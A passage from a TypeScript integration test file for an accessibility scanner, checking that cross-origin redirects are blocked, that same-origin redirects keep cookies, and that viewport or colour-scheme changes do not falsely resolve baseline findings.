    assert.ok(allowedHits.includes('/chain-308'), 'Expected same-origin hop /chain-308 to reach originServer before cross-origin block');
    assert.equal(sinkHits.length, 0, `Top-level cross-origin redirects leaked to sink: ${JSON.stringify(sinkHits)}`);

    // Legitimate same-origin 302 redirect must succeed and preserve Set-Cookie
    const repSame = await runScan(
      parseConfig({ configVersion: 1, origin, pages: [{ id: 'same', path: '/same-redir' }] }, process.cwd())
    );
    assert.equal(repSame.pages.length, 1);
    assert.equal(sameOriginCookieSeen, true, 'Legitimate same-origin redirect must preserve Set-Cookie');
    assert.equal(sinkHits.length, 0);
  } finally {
    await new Promise<void>((r) => originServer.close(() => r()));
    await new Promise<void>((r) => sinkServer.close(() => r()));
  }
});

test('integration: responsive and color scheme changes do not resolve baseline findings', async () => {
  const root = await mkdtemp(join(tmpdir(), 'a11ylens-page-context-'));
  const document = (css: string, button: string) =>
    '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Context demo</title><style>' +
    'button{width:48px;height:48px}' + css + '</style></head><body><main><h1>Context demo</h1>' + button + '</main></body></html>';
  try {
    await writeFile(join(root, 'responsive.html'), document('@media (min-width:800px){#target{display:none}}', '<button id="target"></button>'));
    await writeFile(join(root, 'theme.html'), document('@media (prefers-color-scheme:dark){#target{display:none}}', '<button id="target"></button>'));
    await writeFile(join(root, 'steady.html'), document('', ''));
    const config = {
      configVersion: 1, dir: root, concurrency: 1,
      pages: [
        { id: 'responsive', path: '/responsive.html', colorScheme: 'light' },
        { id: 'theme', path: '/theme.html', viewport: '375x812' },
        { id: 'steady', path: '/steady.html', viewport: '375x812', colorScheme: 'light' },
      ],
    };
    const before = await runScan(parseConfig({ ...config, viewport: '375x812', colorScheme: 'light' }, root));
    const baseline = createBaselineFromReport(before);
    assert.equal(baseline.pages.find((p) => p.pageId === 'responsive')?.rules.find((r) => r.ruleId === 'button-name')?.count, 1);
    assert.equal(baseline.pages.find((p) => p.pageId === 'theme')?.rules.find((r) => r.ruleId === 'button-name')?.count, 1);
    assert.deepEqual(before.pages[0]?.scanContext, { viewport: { width: 375, height: 812 }, colorScheme: 'light' });
    await writeFile(join(root, 'steady.html'), document('', '<button id="regression"></button>'));
    const after = await runScan(parseConfig({ ...config, viewport: '1280x800', colorScheme: 'dark' }, root));
    const diff = compareAgainstBaseline(baseline, after.pages);
    const byPage = new Map(after.pages.map((p) => [p.pageId, p]));
    assert.deepEqual(byPage.get('responsive')?.scanContext, { viewport: { width: 1280, height: 800 }, colorScheme: 'light' });
    assert.deepEqual(byPage.get('theme')?.scanContext, { viewport: { width: 375, height: 812 }, colorScheme: 'dark' });
    assert.deepEqual(byPage.get('steady')?.scanContext, { viewport: { width: 375, height: 812 }, colorScheme: 'light' });
    for (const id of ['responsive', 'theme']) {
      const group = diff.groups.find((g) => g.pageId === id && g.ruleId === 'button-name');
      assert.equal(group?.currentCount, 0);
      assert.equal(group?.confidentResolvedCount, 0);
      assert.equal(group?.ciSignal, 'REVIEW_INDETERMINATE');
    }
    assert.deepEqual(diff.contextChangedPages?.map((p) => p.pageId), ['responsive', 'theme']);
    assert.equal(diff.groups.find((g) => g.pageId === 'steady' && g.ruleId === 'button-name')?.ciSignal, 'FAIL_REGRESSION');
    assert.equal(evaluateGateStatus(after, ['critical', 'serious'], diff).status, 'BLOCKED');
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});
